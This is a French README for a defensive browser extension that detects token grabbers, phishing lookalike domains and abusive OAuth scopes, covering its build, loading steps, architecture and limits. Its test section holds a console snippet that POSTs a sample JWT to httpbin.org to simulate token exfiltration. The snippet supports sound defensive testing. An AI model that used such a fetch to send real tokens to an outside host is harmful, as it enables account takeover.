# Extension — Token Grabber Protection

Extension navigateur Manifest V3 (TypeScript) de détection/blocage :
phishing, exfiltration de tokens, autorisations OAuth abusives, lecture de tokens.

## Prérequis

- Node ≥ 18 (testé sur Node 26)
- Un navigateur Chromium ≥ 111 (Chrome, Edge, Brave)

## Développement

```bash
npm install
npm run build      # bundle dans dist/
npm run watch      # rebuild automatique
npm run typecheck  # vérification TypeScript
npm test           # tests de la logique de détection (22 cas)
```

## Charger l'extension

1. Ouvrir `chrome://extensions` (ou `edge://extensions`, `brave://extensions`).
2. Activer le **mode développeur** (coin supérieur droit).
3. **Charger l'extension non empaquetée** et sélectionner le dossier
   **`extension/dist`** (pas `extension/`).
4. L'icône bouclier apparaît dans la barre d'outils. Cliquer dessus ouvre le
   popup (état, statistiques, alertes récentes). « Réglages avancés » ouvre la
   page d'options.

## Essayer les détections (sans danger)

Ouvrir la console d'un onglet quelconque (`F12`) :

```js
// 1) Lecture de token → alerte "token-access"
localStorage.setItem('auth_token', 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abcDEF123456');
localStorage.getItem('auth_token');

// 2) Exfiltration cross-site → alerte "exfiltration"
fetch('https://httpbin.org/post', {
  method: 'POST',
  body: 'token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abcDEF123456',
});
```

Pour le **phishing**, l'adresse d'un domaine sosie (ex. une URL contenant
`discord-nitro` ou `faceb00k`) déclenche la bannière d'avertissement.
Pour l'**OAuth**, visiter une vraie URL de consentement Google/GitHub demandant
un scope sensible (`https://mail.google.com/`, `repo`…) déclenche une alerte.

## Architecture

| Fichier | Rôle |
|---------|------|
| `src/background/service-worker.ts` | Orchestrateur : observe les requêtes (`webRequest`), route les messages, gère DNR + Native Messaging |
| `src/background/alerts.ts` | Journal, statistiques, notifications, badge |
| `src/background/dnr.ts` | Blocage réseau dynamique (requêtes futures) |
| `src/background/native-host.ts` | Pont vers l'app desktop (bonus, inactif par défaut) |
| `src/content/injected.ts` | **Monde MAIN** : hooks `document.cookie` / `localStorage` / `sendBeacon` — **détection best-effort**, pas un blocage |
| `src/content/content-script.ts` | **Monde ISOLATED** : relais, bannière phishing, détection OAuth |
| `src/lib/phishing.ts` | Sosies (typosquat, homoglyphes, marque embarquée) |
| `src/lib/oauth.ts` + `src/data/oauth-scopes.ts` | Analyse des scopes OAuth |
| `src/lib/exfiltration.ts` | Exfil cross-site **et** kind-mismatch (token typé hors de son domaine) |
| `src/lib/token-patterns.ts` | Reconnaissance de tokens (JWT, Discord, GitHub, Google, entropie) |
| `src/popup/`, `src/options/` | Interface utilisateur |

## Limites assumées (par conception)

- Les **hooks in-page** (monde MAIN) sont **contournables en same-origin** (getter
  natif « propre » via iframe, etc.). Ils servent à *détecter* des scripts tiers
  injectés, pas à empêcher un site de lire ses propres tokens.
- La détection d'exfiltration est **heuristique** : un token obfusqué/chiffré avant
  envoi, ou exfiltré par un canal caché (DNS, WebSocket binaire), peut passer.
- La couche qui *n'est pas* contournable par le JS de la page est le **service
  worker** (observation réseau + DNR). Le reste est de la défense en profondeur,
  complétée par l'app desktop (phase 2) pour le vecteur **grabber natif**.

## Compatibilité Firefox

Ce manifeste cible Chromium. Firefox MV3 diffère (background `scripts`, support
partiel de DNR et des content scripts en monde MAIN) : un manifeste dédié sera
ajouté ultérieurement.
